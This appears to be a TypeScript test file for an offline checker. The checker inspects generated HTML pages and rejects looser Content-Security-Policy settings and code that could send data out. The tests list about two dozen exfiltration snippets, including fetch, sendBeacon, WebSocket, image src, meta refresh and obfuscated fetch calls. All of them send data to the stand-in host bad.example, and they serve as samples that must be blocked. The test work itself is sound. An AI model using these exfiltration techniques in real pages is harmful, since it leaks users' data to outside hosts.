import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { problemsIn } from "./offline-rules";

const POLICY =
  "default-src 'none'; script-src 'sha256-HASH'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'; frame-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none';";

function page(code: string, policy = POLICY, extra = ""): string {
  const hash = createHash("sha256").update(code, "utf8").digest("base64");
  return `<!doctype html>\n<html lang="en-GB">\n<head>\n  <meta http-equiv="Content-Security-Policy" content="${policy.replace("HASH", hash)}" />\n  ${extra}<style>a{color:red}</style>\n</head>\n<body>\n  <script type="module">${code}</script>\n</body>\n</html>`;
}

describe("the offline check", () => {
  test("passes a page that does nothing wrong", () => {
    expect(problemsIn(page('const a=document.createElement("a");a.href=URL.createObjectURL(b);a.click();'))).toEqual([]);
  });

  test.each([
    'fetch("https://bad.example?p="+x)',
    "const f=window.fetch;f(x)",
    "const {fetch:go}=globalThis;go(x)",
    'window["fe"+"tch"](x)',
    'location.href="https://bad.example?p="+x',
    'document.location.assign("https://bad.example")',
    'window.open("https://bad.example?p="+x)',
    'const {open:o}=window;o.call(window,x)',
    'new Image().src="https://bad.example?p="+x',
    'document.createElement("img").src=x',
    'k("img",{src:x})',
    'new WebSocket("wss://bad.example")',
    'navigator.sendBeacon("https://bad.example",x)',
    'import("https://bad.example/x.js")',
    "form.submit()",
    "a.href=blob;b.href=x",
    'navigation.navigate("https://bad.example?p="+x)',
    'a.setAttribute("href","https://bad.example?p="+x);a.click()',
    'e.innerHTML="<meta http-equiv=refresh content=0;url=https://bad.example>"',
    'k("div",{dangerouslySetInnerHTML:{__html:x}})',
    'a["href"]="https://bad.example?p="+x;a.click()',
    'pic.src="https://bad.example?p="+x',
  ])("stops code that could send something out: %s", (code) => {
    expect(problemsIn(page(code)).length).toBeGreaterThan(0);
  });

  test.each([
    ["everything allowed", "default-src 'none'", "default-src *"],
    ["connections allowed", "connect-src 'none'", "connect-src https:"],
    ["forms allowed", " form-action 'none';", ""],
    ["pictures from anywhere", "img-src data: blob:", "img-src * data: blob:"],
    ["any script", "script-src 'sha256-HASH'", "script-src 'sha256-HASH' 'unsafe-inline'"],
  ])("stops a looser policy: %s", (_name, from, to) => {
    expect(POLICY).toContain(from);
    expect(problemsIn(page("1", POLICY.replace(from, to)))).toEqual(["The security policy isn't exactly the one expected."]);
  });

  test("stops anything slipped into the page around the code", () => {
    for (const extra of [
      '<meta http-equiv="refresh" content="0;url=https://bad.example" />',
      '<link rel="stylesheet" href="https://bad.example/x.css" />',
      "<style>a{background:url(https://bad.example/x.png)}</style>",
      "<script>1</script>",
    ]) {
      expect(problemsIn(page("1", POLICY, extra)).length).toBeGreaterThan(0);
    }
  });

  test("stops a script that doesn't match its fingerprint", () => {
    expect(problemsIn(page("const a=1").replace("const a=1", "const a=2")).length).toBeGreaterThan(0);
  });
});
